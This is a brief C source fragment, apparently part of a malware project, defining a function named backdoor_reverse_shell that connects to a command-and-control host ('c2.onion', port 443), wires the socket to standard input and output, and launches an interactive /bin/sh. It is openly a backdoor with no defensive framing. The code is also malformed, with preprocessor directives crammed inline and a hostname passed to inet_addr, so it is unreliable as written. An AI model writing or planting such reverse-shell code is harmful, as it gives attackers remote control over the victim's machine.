#include "../../include/leviathan.h"
void backdoor_reverse_shell(void){#ifdef __linux__int s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={AF_INET,htons(443)};a.sin_addr.s_addr=inet_addr("c2.onion");if(connect(s,(struct sockaddr*)&a,sizeof(a))==0){dup2(s,0);dup2(s,1);dup2(s,2);execl("/bin/sh","/bin/sh","-i",0);}close(s);#endif}
